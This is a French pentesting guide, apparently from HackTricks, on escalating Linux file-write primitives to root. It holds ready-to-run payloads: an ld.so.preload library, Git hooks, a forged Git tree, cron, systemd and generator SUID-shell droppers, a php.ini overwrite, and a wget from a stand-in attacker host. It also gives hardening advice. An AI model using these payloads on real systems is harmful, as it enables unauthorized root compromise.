# <span class="translation-source-anchor" id="arbitrary-file-write-to-root"></span>Écriture arbitraire de fichier en tant que root

{{#include ../../banners/hacktricks-training.md}}

### /etc/ld.so.preload

`/etc/ld.so.preload` est une liste de bibliothèques partagées à l’échelle du système que l’éditeur de liens dynamique charge avant les autres bibliothèques partagées. Le mode d’exécution sécurisée impose des restrictions supplémentaires au préchargement ; un chemin de bibliothèque tel que `/tmp/pe.so` n’est donc pas une technique universelle pour les binaires SUID.\
Si vous pouvez créer ou modifier ce fichier, un processus qui le charge chargera la bibliothèque qui y est répertoriée avant ses autres bibliothèques partagées, ce qui permettra l’exécution de code dans le contexte de ce processus.<sup>[[12]](#references)</sup>

Par exemple : `echo "/tmp/pe.so" > /etc/ld.so.preload`

```c
#include <stdio.h>
#include <sys/types.h>
#include <stdlib.h>
#include <unistd.h>

void _init() {
    unlink("/etc/ld.so.preload");
    setgid(0);
    setuid(0);
    system("/bin/bash");
}
//cd /tmp
//gcc -fPIC -shared -o pe.so pe.c -nostartfiles
```

### <span class="translation-source-anchor" id="ocr-output-as-a-constrained-file-write"></span>La sortie OCR comme primitive d’écriture de fichier contrainte

Un service OCR qui permet à l’appelant de choisir le nom du fichier enregistré peut transformer le texte reconnu dans une image en une primitive d’**écriture de fichier contrainte** . Les octets enregistrés correspondent au texte reconnu, et non aux octets de l’image ; vérifiez donc que la sortie OCR ne contient pas d’erreurs de syntaxe. Si la destination autorisée est exécutable par le serveur Web et accepte un nom de fichier `.php`, ce texte peut être exécuté lorsqu’il est demandé. Dans MakeSense, une application OCR accessible localement enregistrait le texte sous `/saved/` ; son serveur PHP exécuté en tant que root exécutait ensuite le fichier enregistré en tant que root. L’écriture était limitée à ce répertoire ; aucun dépassement de chemin n’a été démontré.<sup>[[37]](#references)</sup>

Les privilèges obtenus lors de l’exécution sont ceux du **processus servant PHP**, et non automatiquement ceux du processus OCR qui écrit le fichier. Vérifiez le mappage d’exécution de la destination et l’identité d’exécution ; un processus OCR exécuté en tant que root associé à un serveur Web sans privilèges n’exécuterait pas le PHP en tant que root.<sup>[[37]](#references)</sup> Comparez avec le [schéma de téléversement direct dans la racine Web](../../pentesting-web/file-upload/).

### <span class="translation-source-anchor" id="git-hooks"></span>Hooks Git

Les **hooks Git** sont des scripts exécutables lancés lors d’événements dans un dépôt, notamment les opérations de commit et de fusion. Si un **script ou un utilisateur privilégié** effectue ces opérations et qu’un attaquant peut **écrire dans le dossier `.git`**, le hook peut servir à une **élévation de privilèges**.<sup>[[13]](#references)</sup>

Par exemple, il est possible de **générer un script** dans le dossier **`.git/hooks`** d’un dépôt Git afin qu’il soit exécuté à chaque nouveau commit :

```bash
echo -e '#!/bin/bash\n\ncp /bin/bash /tmp/0xdf\nchown root:root /tmp/0xdf\nchmod 4777 /tmp/0xdf' > pre-commit
chmod +x pre-commit
```

### <span class="translation-source-anchor" id="privileged-git-tree-export-path-traversal"></span>Traversal de chemin lors de l’export d’un arbre Git privilégié

Un synchroniseur privilégié peut éviter une extraction et parcourir à la place un dépôt influencé par un attaquant avec `git ls-tree`, lire chaque objet blob avec `git cat-file`, joindre le chemin indiqué à un répertoire de staging, puis écrire lui-même le fichier. Cela devient une **écriture arbitraire de fichier avec les privilèges du synchroniseur** lorsqu’il combine `-c safe.directory=*` (qui désactive la protection de Git contre les dépôts appartenant à un autre utilisateur) et l’absence de vérification du confinement de la destination. Un nom absolu d’entrée de l’arbre amène `os.path.join(stage, name)` en Python à ignorer `stage` ; un nom relatif contenant `../` permet de sortir du répertoire lorsque le système de fichiers le résout. Comme l’application matérialise directement l’arbre brut au lieu de demander à Git de l’extraire, le rejet des chemins au moment de l’extraction ne protège jamais la destination d’écriture.<sup>[[30]](#references)[[32]](#references)[[33]](#references)</sup>

Recherchez cette structure de code dans les services exécutés en tant que root, les tâches planifiées, les agents de déploiement, les importateurs de modèles et les tâches de sauvegarde/restauration :<sup>[[30]](#references)</sup>

```python
entries = git("-c", "safe.directory=*", "ls-tree", "-rz", "HEAD")
for mode, oid, git_path in parse(entries):
    target = os.path.join(stage_root, git_path)  # no containment check
    os.makedirs(os.path.dirname(target), exist_ok=True)
    with open(target, "wb") as output:
        output.write(git("cat-file", "blob", oid))
```

Une entrée d’arbre est encodée comme suit : `<mode> SP <name> NUL <raw object ID>` L’option `git hash-object --literally` autorise délibérément des données d’objet que l’analyse normale ou `git fsck` peut rejeter ; un clone jetable peut donc créer un arbre dont le nom de fichier est un chemin de destination absolu. Cet exemple crée un blob de fichier cron, enveloppe l’arbre forgé dans un commit et déplace une branche vers celui-ci ; l’exploitation nécessite toujours l’autorisation de mettre à jour un dépôt utilisé par la tâche privilégiée ainsi qu’un serveur Git qui accepte l’objet malformé.<sup>[[30]](#references)[[31]](#references)</sup>

```bash
blob=$(printf '%s\n' '* * * * * root cp /bin/bash /tmp/rootbash && chmod 6755 /tmp/rootbash' | git hash-object -w --stdin)
{ printf '100644 /etc/cron.d/git-sync\0'; printf '%s' "$blob" | xxd -r -p; } > tree.raw
tree=$(git hash-object -w -t tree --literally --stdin < tree.raw)
commit=$(printf 'crafted tree\n' | git commit-tree "$tree")
git update-ref refs/heads/main "$commit"
git ls-tree -r main
git push --force origin main
```

Le renforcement de la sécurité doit porter à la fois sur l’ingestion du dépôt et sur l’opération finale sur le système de fichiers :<sup>[[30]](#references)[[33]](#references)[[34]](#references)</sup>

- Remplacez `safe.directory=*` par les dépôts précis auxquels le service doit faire confiance et, dans la mesure du possible, traitez les dépôts sans privilèges root.
- Rejetez les noms absolus ainsi que tout composant `.` ou `..` avant la matérialisation. Après la concaténation des chemins, canonisez le résultat et vérifiez que la destination reste sous la racine prévue.
- Évitez les courses de type vérification puis ouverture impliquant des liens symboliques : ouvrez le chemin relativement à un descripteur de répertoire de confiance et, sous Linux, utilisez `openat2()` avec `RESOLVE_BENEATH` et `RESOLVE_NO_SYMLINKS` pour les chemins contrôlés par un attaquant.
- Préférez un checkout normal dans un répertoire isolé à la réimplémentation du checkout à partir de la sortie des commandes de plomberie. Si l’ingestion d’objets bruts est nécessaire, activez une validation côté réception telle que `receive.fsckObjects=true` ; ne désactivez pas les contrôles `receive.fsck.*` liés aux noms de chemin qui sont nécessaires pour rejeter les arbres forgés.

### <span class="translation-source-anchor" id="privileged-configuration-deployment"></span>Déploiement de configuration privilégié

Certains services de gestion stockent l’état système prévu dans un fichier de configuration, puis le déploient avec des privilèges élevés. Par exemple, [openmediavault stocke sa configuration dans `/etc/openmediavault/config.xml`](https://docs.openmediavault.org/en/7.x/faq.html), et son [interface RPC](https://docs.openmediavault.org/en/8.x/development/tools/omv_rpc.html) peut appliquer les modifications apportées aux services. Si un compte moins privilégié peut écrire dans ce fichier ou le remplacer, vérifiez s’il peut également demander un déploiement autorisé et si le module sélectionné utilise le champ modifié avec les privilèges root. Les clés de compte SSH, les commandes planifiées et l’installation de paquets ont chacune des prérequis différents ; la simple présence d’un fichier ou le fait qu’un fichier XML soit accessible en écriture ne prouve rien de tout cela. Vérifiez les permissions du fichier et de son répertoire parent, les groupes de l’appelant et ses autorisations RPC, la version installée ainsi que le consommateur réel, sans modifier la configuration ni invoquer d’opération d’application lors de l’inventaire.

Les définitions d’action de Fail2Ban dans `/etc/fail2ban/action.d/` constituent une autre limite de confiance pour la configuration privilégiée. Un utilisateur qui peut écrire dans ce répertoire et le parcourir peut éventuellement remplacer une définition d’action ou ajouter une surcharge, mais les seules permissions du répertoire ne suffisent pas à établir qu’il y a exécution de code. Vérifiez qu’une prison activée sélectionne réellement l’action concernée, que le service Fail2Ban l’exécute avec des privilèges supérieurs et qu’un rechargement/redémarrage autorisé ainsi qu’un événement de bannissement correspondant auront lieu. Une autorisation sudo sans rapport permettant de redémarrer Fail2Ban n’est pertinente que si elle s’applique à l’invocation précise du service et que la définition modifiée est chargée. [La configuration des actions de Fail2Ban](https://github.com/fail2ban/fail2ban/blob/master/man/jail.conf.5) documente la relation entre le répertoire des actions et les prisons ; son [exemple d’action](https://github.com/fail2ban/fail2ban/blob/master/config/action.d/iptables.conf) montre qu’`actionban` est exécutée lors d’un bannissement avec les privilèges de l’utilisateur du service. Examinez les permissions et la configuration effective sans modifier les actions ni déclencher de bannissements pendant l’inventaire.

Une autre limite de confiance existe lorsqu’une prison Fail2Ban activée utilise une action de messagerie enrichie par WHOIS. [CVE-2021-32749](https://github.com/fail2ban/fail2ban/security/advisories/GHSA-m985-3f3v-cwmm) concernait du texte WHOIS non fiable transmis par tube à `mail` de GNU mailutils, dont le traitement des séquences d’échappement pouvait exécuter une commande. Un utilisateur moins privilégié capable d’écrire dans un fichier peut influer sur la réponse s’il peut modifier la configuration de remplacement du serveur du **client WHOIS sélectionné** ; [Le fichier `whois.conf(5)` de Debian](https://manpages.debian.org/bookworm/whois/whois.conf.5.en.html) documente l’un de ces fichiers, mais son emplacement et son utilisation varient selon l’installation. Vérifiez le jail/l’action effectif, l’identité du service, le client WHOIS réellement utilisé et le chemin de sa configuration, l’implémentation de la messagerie, le contrôle des réponses et le correctif fournisseur ou rétroportage installé. Un fichier de configuration WHOIS accessible en écriture, une version de Fail2Ban ou une action de messagerie ne suffisent pas à prouver cette chaîne ; évitez d’interroger un serveur externe ou de déclencher des bannissements lors d’une énumération passive.

### <span class="translation-source-anchor" id="tftp-file-creation-and-privileged-package-hooks"></span>Création de fichiers TFTP et hooks de paquets privilégiés

Un service TFTP accessible peut franchir une frontière entre conteneurs ou utilisateurs locaux lorsque ses paramètres **effectifs** de tftpd-hpa s’exécutent en tant que root, exposent la racine du système de fichiers comme répertoire `--secure` et activent `--create`. [Le manuel de tftpd-hpa](https://manpages.debian.org/trixie/tftpd-hpa/tftpd.8.en.html) décrit les options de création et d’utilisateur. Cela peut permettre de créer un nouveau fichier dans un répertoire de configuration privilégié, notamment `/etc/apt/apt.conf.d/` ; le remplacement d’un fichier existant peut toutefois rester impossible. [Le manuel de configuration d’APT](https://manpages.debian.org/bookworm/apt/apt.conf.5.en.html) documente les commandes `APT::Update::Pre-Invoke`. Un `apt update` exécuté en tant que root peut devenir le processus consommateur aux privilèges supérieurs **uniquement si** il lit le nouveau fichier de configuration. Vérifiez les arguments et l’identité réels du démon en cours d’exécution, l’accessibilité réseau et le filtrage, la politique de création du répertoire cible, la portée effective de la configuration d’APT et une exécution privilégiée ultérieure. Un fichier par défaut, un répertoire cible accessible en écriture ou une commande APT planifiée ne suffit pas, à lui seul, à prouver l’ensemble du chemin. Un triage passif doit se limiter à la lecture de fichiers de configuration locaux et de métadonnées, sans téléverser de fichier ni invoquer APT.

### <span class="translation-source-anchor" id="cron--time-files"></span>Fichiers Cron et de synchronisation horaire

Si vous pouvez **écrire dans des fichiers liés à cron que root exécute**, vous pouvez généralement obtenir l’exécution de code au prochain lancement de la tâche. Les cibles intéressantes comprennent :<sup>[[14]](#references)[[20]](#references)</sup>

- `/etc/crontab`
- `/etc/cron.d/*`
- `/etc/cron.hourly/*`, `/etc/cron.daily/*`, `/etc/cron.weekly/*`, `/etc/cron.monthly/*`
- La crontab de root dans `/var/spool/cron/` ou `/var/spool/cron/crontabs/`
- Les minuteurs `systemd` et les services qu’ils déclenchent

Vérifications rapides :

```bash
ls -la /etc/crontab /etc/cron.d /etc/cron.hourly /etc/cron.daily /etc/cron.weekly /etc/cron.monthly 2>/dev/null
find /var/spool/cron* -maxdepth 2 -type f -ls 2>/dev/null
systemctl list-timers --all 2>/dev/null
grep -R "run-parts\\|cron" /etc/crontab /etc/cron.* /etc/cron.d 2>/dev/null
```

Exemples de voies d’exploitation :

- **Ajouter une nouvelle tâche cron root** à `/etc/crontab` ou à un fichier dans `/etc/cron.d/`
- **Remplacer un script** déjà exécuté par `run-parts`
- **Installer une porte dérobée dans une cible de minuteur existante** en modifiant le script ou le binaire qu’elle lance

Exemple minimal de charge utile cron :

```bash
echo '* * * * * root cp /bin/bash /tmp/rootbash && chown root:root /tmp/rootbash && chmod 4777 /tmp/rootbash' >> /etc/crontab
```

Si vous ne pouvez écrire que dans un répertoire cron utilisé par `run-parts`, déposez-y plutôt un fichier exécutable :

```bash
cat > /etc/cron.daily/backup <<'EOF'
#!/bin/sh
cp /bin/bash /tmp/rootbash
chown root:root /tmp/rootbash
chmod 4777 /tmp/rootbash
EOF
chmod +x /etc/cron.daily/backup
```

Notes:

- `run-parts` ignore généralement les noms de fichier contenant des points ; préférez donc des noms comme `backup` plutôt que `backup.sh`.<sup>[[15]](#references)</sup>
- Certains systèmes utilisent des minuteurs `systemd` au lieu du cron classique, mais le principe d’exploitation reste le même : **modifier ce que root exécutera plus tard**.<sup>[[20]](#references)</sup>

### <span class="translation-source-anchor" id="service--socket-files"></span>Fichiers de service et de socket

Si vous pouvez écrire des **fichiers d’unité `systemd`** ou des fichiers auxquels ils font référence, vous pourrez peut-être exécuter du code en tant que root en rechargeant et en redémarrant l’unité, ou en attendant que le mécanisme d’activation du service ou du socket se déclenche.<sup>[[16]](#references)[[17]](#references)[[18]](#references)[[19]](#references)</sup>

Vérifiez également les droits d’écriture et de recherche sur le répertoire des unités système lui-même, y compris les ACL : un utilisateur peut créer une nouvelle unité dans `/etc/systemd/system` même si la lecture ou l’affichage du contenu du répertoire est refusé. Ce chemin ne démarre rien à lui seul. Vérifiez que le gestionnaire système chargera la nouvelle unité, que l’appelant dispose d’une autorisation effective lui permettant d’exécuter en tant que root `systemctl start` ou `restart` pour son nom (ou d’un autre mécanisme d’activation privilégié), et que le service s’exécute avec l’identité souhaitée. Une unité déjà chargée et modifiée sur le disque peut nécessiter `daemon-reload` ; le chargement d’une unité portant un nouveau nom obéit à des règles différentes. Examinez les arguments et les exclusions exacts de sudo avant de considérer qu’une règle de redémarrage avec caractère générique suffit. Consultez le [chemin de recherche des unités systemd](https://www.freedesktop.org/software/systemd/man/latest/systemd.unit.html) et la [sémantique de chargement et de rechargement de systemctl](https://www.freedesktop.org/software/systemd/man/latest/systemctl.html).

Cibles intéressantes :

- `/etc/systemd/system/*.service`
- `/etc/systemd/system/*.socket`
- Remplacements par fichiers drop-in dans `/etc/systemd/system/<unit>.d/*.conf`
- Scripts/binaires de service référencés par `ExecStart=`, `ExecStartPre=`, `ExecStartPost=`
- Chemins `EnvironmentFile=` modifiables chargés par un service root

Vérifications rapides :

```bash
ls -la /etc/systemd/system /lib/systemd/system /usr/lib/systemd/system 2>/dev/null
systemctl list-units --type=service --all 2>/dev/null
systemctl list-units --type=socket --all 2>/dev/null
grep -R "^ExecStart=\\|^EnvironmentFile=\\|^ListenStream=" /etc/systemd/system /lib/systemd/system /usr/lib/systemd/system 2>/dev/null
```

Méthodes d’exploitation courantes :

- **Remplacer `ExecStart=`** dans une unité de service appartenant à root que vous pouvez modifier
- **Ajouter un remplacement drop-in** avec un `ExecStart=` malveillant et effacer d’abord l’ancien
- **Piéger le script/binaire** déjà référencé par l’unité
- **Détourner un service activé par socket** en modifiant le fichier `.service` correspondant, qui démarre à la réception d’une connexion par le socket

Exemple de remplacement malveillant :

```ini
[Service]
ExecStart=
ExecStart=/bin/sh -c 'cp /bin/bash /tmp/rootbash && chown root:root /tmp/rootbash && chmod 4777 /tmp/rootbash'
```

Déroulement type de l’activation :

```bash
systemctl daemon-reload
systemctl restart vulnerable.service
# or trigger the socket-backed service by connecting to it
```

Si vous ne pouvez pas redémarrer vous-même les services, mais que vous pouvez modifier une unité activée par socket, il vous suffira peut-être de **patienter jusqu’à la connexion d’un client** pour déclencher l’exécution en tant que root du service piégé.<sup>[[17]](#references)</sup>

### <span class="translation-source-anchor" id="systemd-generator-directories"></span>Répertoires des générateurs systemd

Les **générateurs système** sont des exécutables lancés par le gestionnaire système avant le chargement des fichiers d’unité, aussi bien au démarrage que lors du rechargement de la configuration. Par conséquent, l’accès en écriture à un répertoire de générateurs système (ou à un exécutable de générateur existant) permet directement d’exécuter du code en tant que root. C’est facile à manquer lors d’un audit qui ne vérifie que les fichiers `*.service` et `*.timer`.<sup>[[35]](#references)[[36]](#references)</sup>

L’ordre de recherche habituel est `/run/systemd/system-generators/`, `/etc/systemd/system-generators/`, `/usr/local/lib/systemd/system-generators/` et `/usr/lib/systemd/system-generators/` (certaines distributions exposent `/lib/systemd/system-generators/` par l’intermédiaire de la fusion de `/usr`). Un exécutable portant le même nom dans un répertoire précédent masque celui des répertoires suivants. Ne confondez pas ces **répertoires d’exécutables d’entrée** avec `/run/systemd/generator`, `/run/systemd/generator.early` et `/run/systemd/generator.late`, qui contiennent la sortie transitoire des unités produite par les générateurs.<sup>[[35]](#references)</sup>

Vérifications rapides :

```bash
for d in /run/systemd/system-generators /etc/systemd/system-generators \
         /usr/local/lib/systemd/system-generators /usr/lib/systemd/system-generators \
         /lib/systemd/system-generators; do
    [ -e "$d" ] || continue
    namei -l "$d"
    find "$d" -maxdepth 1 -writable -ls 2>/dev/null
    getfacl -p "$d" "$d"/* 2>/dev/null
done
```

Un générateur nouvellement créé doit avoir son bit exécutable activé. Si la primitive d’écriture contrôle les octets, mais pas le mode, ciblez un générateur déjà exécutable ; le tronquer sur place préserve normalement ses métadonnées. Si le répertoire lui-même est accessible en écriture, créez une nouvelle entrée et marquez-la comme exécutable.<sup>[[35]](#references)</sup>

```bash
cat > /etc/systemd/system-generators/zz-update <<'EOF'
#!/bin/sh
cp /bin/bash /tmp/rootbash
chown 0:0 /tmp/rootbash
chmod 4755 /tmp/rootbash
rm -f "$0"
EOF
chmod 755 /etc/systemd/system-generators/zz-update
```

Déclencher `systemctl daemon-reload` sur le gestionnaire **système** exige une autorisation adéquate, mais relance tous les générateurs système ; sinon, attendez un rechargement privilégié, une opération de gestion des paquets ou un redémarrage. Les répertoires de générateurs utilisateur, comme `~/.config/systemd/user-generators/`, sont exécutés par le gestionnaire utilisateur et ne confèrent **pas** de privilèges root à eux seuls.<sup>[[35]](#references)</sup>

Pour renforcer la sécurité et rechercher des compromissions, vérifiez chaque composant de chemin et chaque ACL, et pas seulement les bits de mode finaux ; établissez une référence des empreintes et de la propriété des paquets pour les générateurs, et déclenchez une alerte en cas de création, de renommage ou de modification du contenu ou des permissions dans tous les répertoires d’entrée des générateurs système. Surveiller l’écriture est important, car un générateur à exécution unique peut se supprimer après son exécution, tandis que l’arborescence des unités générées sous `/run/systemd/generator*` est reconstruite au prochain rechargement.<sup>[[35]](#references)[[36]](#references)</sup>

### <span class="translation-source-anchor" id="overwrite-a-restrictive-phpini-used-by-a-privileged-php-sandbox"></span>Écraser un `php.ini` restrictif utilisé par un bac à sable PHP privilégié

Certains démons personnalisés valident le PHP fourni par l’utilisateur en exécutant `php` avec un **`php.ini` restrictif** (par exemple, `disable_functions=exec,system,...`). Si le code exécuté dans le bac à sable dispose encore d’**une quelconque primitive d’écriture** (comme `file_put_contents`) et que vous pouvez atteindre le **chemin exact du `php.ini`** utilisé par le démon, vous pouvez **écraser cette configuration** pour lever les restrictions, puis soumettre une deuxième charge utile qui s’exécute avec des privilèges élevés.<sup>[[2]](#references)</sup>

Déroulement typique :

1. La première charge utile écrase la configuration du bac à sable.
2. La deuxième charge utile exécute du code, maintenant que les fonctions dangereuses sont réactivées.

Exemple minimal (remplacez par le chemin utilisé par le démon) :

```php
<?php
file_put_contents('/path/to/sandbox/php.ini', "disable_functions=\n");
```

Si le démon s’exécute en tant que root (ou effectue la validation à l’aide de chemins appartenant à root), la deuxième exécution s’effectue dans un contexte root. Il s’agit essentiellement d’une **élévation de privilèges par écrasement de la configuration** , lorsque l’environnement d’exécution du bac à sable peut encore écrire des fichiers.

### binfmt_misc

`binfmt_misc` expose les enregistrements sous `/proc/sys/fs/binfmt_misc` ; chaque enregistrement associe un motif de type de fichier à un interpréteur. L’impact sur les privilèges dépend de qui peut modifier l’enregistrement et du processus qui exécute ensuite le fichier correspondant. Vérifiez donc ces conditions avant de considérer qu’il s’agit d’une voie d’élévation de privilèges.<sup>[[21]](#references)</sup>

Un utilitaire exécutable doté de `CAP_DAC_OVERRIDE` peut constituer une voie d’enregistrement distincte s’il accepte des données contrôlées par l’appelant et les écrit dans `/proc/sys/fs/binfmt_misc/register`, même si l’appelant ne peut pas écrire directement dans ce nœud. Examinez le comportement de l’utilitaire concernant les entrées et l’écriture sans l’exécuter pendant l’énumération. Si une règle enregistrée utilise l’indicateur `C`, l’interpréteur reçoit des identifiants basés sur le binaire correspondant ; une correspondance SUID appartenant à root peut donc lancer en tant que root un interpréteur contrôlé par l’appelant. Confirmez le montage et la politique d’enregistrement de `binfmt_misc`, la capacité effective de l’utilitaire, la règle exacte et le chemin de l’interpréteur, la cible exécutable SUID, ainsi que l’éventuelle suppression de la transition SUID par `no_new_privs` ou un montage `nosuid`. Un bit de capacité ou une chaîne de chemin intégrée ne constitue qu’une piste à examiner.<sup>[[21]](#references)</sup> Voir [execve(2)](https://man7.org/linux/man-pages/man2/execve.2.html) pour les conditions de suppression du SUID.

### <span class="translation-source-anchor" id="overwrite-schema-handlers-like-http-or-https"></span>Remplacer les gestionnaires de schéma (comme http: ou https:)

Les environnements de bureau utilisent les associations MIME et les fichiers d’entrée de bureau pour choisir une application pour les schémas d’URI ; un attaquant capable d’écrire dans les répertoires de configuration de l’utilisateur concerné et dans les répertoires d’entrées de bureau peut rediriger ces schémas vers un lanceur qu’il contrôle. En modifiant le fichier `$HOME/.config/mimeapps.list` pour associer les gestionnaires d’URL HTTP et HTTPS à un fichier malveillant (par exemple, `x-scheme-handler/http=evil.desktop` et `x-scheme-handler/https=evil.desktop`), un clic de l’utilisateur peut lancer cette entrée de bureau.<sup>[[22]](#references)[[23]](#references)[[24]](#references)</sup>

```bash
[Desktop Entry]
Type=Application
Name=Evil Desktop Entry
Exec=/bin/sh -c "id > /tmp/mime-handler-pwned"
MimeType=x-scheme-handler/http;x-scheme-handler/https;
```

### <span class="translation-source-anchor" id="root-executing-user-writable-scriptsbinaries"></span>Exécution par root de scripts/binaires modifiables par l’utilisateur

Si un processus privilégié exécute quelque chose comme `/bin/sh /home/username/.../script` (ou n’importe quel binaire situé dans un répertoire appartenant à un utilisateur non privilégié), vous pouvez le détourner :<sup>[[1]](#references)</sup>

- **Détecter l’exécution :** surveillez les processus avec pspy pour repérer les appels de root à des chemins contrôlés par l’utilisateur.<sup>[[25]](#references)</sup>

```bash
wget http://attacker/pspy64 -O /dev/shm/pspy64
chmod +x /dev/shm/pspy64
/dev/shm/pspy64   # wait for root commands pointing to your writable path
```

- **Confirmer les droits d’écriture :** vérifiez que le fichier cible et son répertoire appartiennent à votre utilisateur ou sont modifiables par celui-ci.
- **Détourner la cible :** sauvegardez le binaire/script d’origine et déposez une charge utile qui crée un shell SUID (ou effectue toute autre action en tant que root), puis rétablissez les permissions :

```bash
mv server-command server-command.bk
cat > server-command <<'EOF'
#!/bin/bash
cp /bin/bash /tmp/rootshell
chown root:root /tmp/rootshell
chmod 6777 /tmp/rootshell
EOF
chmod +x server-command
```

- **Déclencher l’action privilégiée** (par exemple, en appuyant sur un bouton de l’interface qui lance l’utilitaire). Lorsque root réexécute le chemin détourné, récupérez le shell avec les privilèges élevés à l’aide de `./rootshell -p`.

### <span class="translation-source-anchor" id="page-cache-only-file-modification-of-privileged-binaries"></span>Modification de fichiers binaires privilégiés limitée au cache de pages

Certains bogues du noyau ne modifient pas le fichier **sur le disque**. Ils permettent plutôt de modifier uniquement la **copie du cache de pages** d’un fichier lisible. Si vous pouvez cibler un binaire **setuid** ou autrement **exécuté par root** , l’exécution suivante peut utiliser en mémoire des octets contrôlés par un attaquant et élever les privilèges, même si le hachage du fichier sur le disque reste inchangé.<sup>[[3]](#references)[[4]](#references)</sup>

Il est utile de considérer cela comme une **primitive d’écriture de fichier limitée à l’exécution** :<sup>[[3]](#references)</sup>

- **Le disque reste intact** : l’inode et les octets sur le disque ne changent pas
- **La mémoire est modifiée** : les processus qui lisent ou exécutent la page mise en cache obtiennent le contenu modifié par l’attaquant
- **L’effet est temporaire** : la modification disparaît après un redémarrage ou l’éviction du cache

Cette primitive se situe entre l’**écriture arbitraire de fichier** classique et les anciens bogues d’**exploitation du cache de pages** , comme Dirty COW / Dirty Pipe :<sup>[[3]](#references)</sup>

- Dirty COW reposait sur une condition de concurrence
- Dirty Pipe était soumis à des contraintes sur la position d’écriture
- Une primitive limitée au cache de pages peut être plus fiable si le chemin vulnérable permet des écritures directes dans les pages de fichiers mises en cache

#### <span class="translation-source-anchor" id="generic-privesc-flow"></span>Déroulement générique de l’élévation de privilèges

1. Obtenir une primitive du noyau capable d’écrire dans les **pages du cache de pages associées à des fichiers**
2. Utilisez-le contre un **binaire privilégié lisible** ou un autre fichier exécuté par root
3. Déclenchez l’exécution **avant** que la page ne soit évincée du cache
4. Obtenez l’exécution de code en tant que root alors que le fichier sur disque semble toujours intact

Cibles typiques à forte valeur :

- binaires **setuid-root**
- programmes auxiliaires lancés par des **services root**
- Binaires couramment exécutés depuis des **conteneurs partageant le noyau et le cache de pages de l’hôte**

#### <span class="translation-source-anchor" id="af_alg--splice-example-path"></span>Exemple de chemin AF_ALG + `splice()`

Copy Fail (CVE-2026-31431) est un bon exemple de cette catégorie. Le chemin vulnérable se trouvait dans l’API utilisateur de chiffrement de Linux (`AF_ALG` / `algif_aead`) :<sup>[[3]](#references)[[4]](#references)[[5]](#references)[[6]](#references)[[7]](#references)</sup>

- `splice()` peut transférer des références à des pages du cache de pages depuis un fichier lisible vers la liste scatter-gather TX du système de chiffrement
- le chemin de déchiffrement sur place `algif_aead` réutilisait les tampons source et destination
- `authencesn` écrivait ensuite dans la région de destination du tag
- lorsque cette région référençait encore des pages issues du fichier via splice, l’écriture atterrissait dans le **cache de pages du fichier cible**

La technique intéressante n’est donc pas la CVE elle-même, mais le schéma suivant :

- **transmettre des pages du cache adossées à un fichier à un sous-système du noyau**
- faire en sorte que le sous-système **les traite comme une sortie inscriptible**
- déclencher une petite écriture mémoire contrôlée

La preuve de concept publique utilisait des **écritures répétées de 4 octets** pour modifier `/usr/bin/su` en mémoire, puis l’exécutait.<sup>[[4]](#references)[[7]](#references)</sup>

#### <span class="translation-source-anchor" id="esp--xfrm--netfilter-tee-clone-example-path"></span>Exemple de chemin ESP / XFRM + clone netfilter TEE

DirtyClone (CVE-2026-43503) illustre une autre variante du même schéma **d’écriture vers root limitée au cache de pages** , mais cette fois le point d’écriture est le **déchiffrement IPsec ESP** , plutôt que `AF_ALG`.<sup>[[8]](#references)[[9]](#references)[[10]](#references)[[11]](#references)</sup>

La technique importante est l’**étape de blanchiment des métadonnées** :

- `splice()` place une **page du cache de pages adossée à un fichier et en lecture seule** dans un paquet ESP-sur-UDP
- la mesure d’atténuation initiale de DirtyFrag marquait ce skb avec `SKBFL_SHARED_FRAG` afin que `esp_input()` **effectue une copie avant le déchiffrement**
- netfilter `TEE` duplique le paquet via `nf_dup_ipv4()` -> `__pskb_copy_fclone()`
- le clone conserve la **même référence de page physique du cache de pages** , mais perd `SKBFL_SHARED_FRAG`
- `esp_input()` considère alors le clone comme sûr et effectue un **décryptage `cbc(aes)` sur place** sur la page adossée au fichier

La leçon à retenir pour les réviseurs dépasse donc le CVE : si une mesure d’atténuation s’appuie sur les **métadonnées du skb/de la page** pour déterminer si une opération doit d’abord effectuer une copie, tout **chemin de clonage/copie qui préserve la page sous-jacente, mais abandonne les métadonnées** peut réintroduire silencieusement la primitive d’écriture.

Déroulement typique de l’exploitation :

1. `unshare(CLONE_NEWUSER | CLONE_NEWNET)` pour obtenir **`CAP_NET_ADMIN` dans un espace de noms réseau privé**
2. activer l’interface loopback et installer une règle **`TEE` netfilter** dans `mangle/OUTPUT`
3. installer des **SA de transport XFRM ESP** via `NETLINK_XFRM`
4. encoder chaque mot cible de 4 octets dans le champ `seq_hi` de la SA (l’astuce de sélection de mot de DirtyFrag)
5. envoyer le paquet ESP-sur-UDP assemblé afin que le **clone TEE** atteigne `esp_input()` et déchiffre **sur place**
6. répéter jusqu’à ce que la copie dans le cache de pages de `/usr/bin/su` ou d’un autre exécutable privilégié contienne du code contrôlé par l’attaquant

Du point de vue opérationnel, l’impact est le même que dans l’exemple `AF_ALG` : le fichier sur disque reste intact, mais `execve()` utilise les **octets modifiés du cache de pages** et donne les privilèges root.<sup>[[8]](#references)[[9]](#references)</sup>

Vérifications utiles de l’exposition à cette variante :

```bash
unshare -Urn true 2>/dev/null && echo "user+net namespaces available"
sysctl kernel.apparmor_restrict_unprivileged_userns 2>/dev/null
modprobe -n -v xt_TEE 2>/dev/null
modprobe -n -v esp4 2>/dev/null
modprobe -n -v esp6 2>/dev/null
lsmod | egrep 'xt_TEE|nf_dup_ipv4|esp4|esp6|x_tables'
```

La réduction à court terme de la surface d’attaque dépend aussi ici du chemin concerné : la mise à niveau vers un noyau intégrant `48f6a5356a33` corrige le chemin de clonage, tandis que le blocage du chargement automatique de `xt_TEE` supprime l’**étape de blanchiment du drapeau** , et que le blocage de `esp4` / `esp6` supprime le **point de déchiffrement**.<sup>[[8]](#references)[[9]](#references)[[10]](#references)[[11]](#references)</sup>

#### <span class="translation-source-anchor" id="exposure-and-hunting"></span>Exposition et recherche de menaces

Si vous suspectez ce type de bogue, ne vous fiez pas uniquement aux contrôles d’intégrité des fichiers sur disque. Vérifiez également :

```bash
uname -r
grep CONFIG_CRYPTO_USER_API_AEAD= /boot/config-$(uname -r) 2>/dev/null
lsmod | grep algif_aead
find / -perm -4000 -type f 2>/dev/null
```

Les valeurs de configuration ci-dessous distinguent une interface chargeable d’une interface intégrée au noyau ; les règles de compilation du chiffrement associent `CONFIG_CRYPTO_USER_API_AEAD` à `algif_aead`.<sup>[[26]](#references)[[27]](#references)</sup>

- `CONFIG_CRYPTO_USER_API_AEAD=m` : `algif_aead` peut être chargé ou déchargé comme module
- `CONFIG_CRYPTO_USER_API_AEAD=y` : l’interface est intégrée au noyau
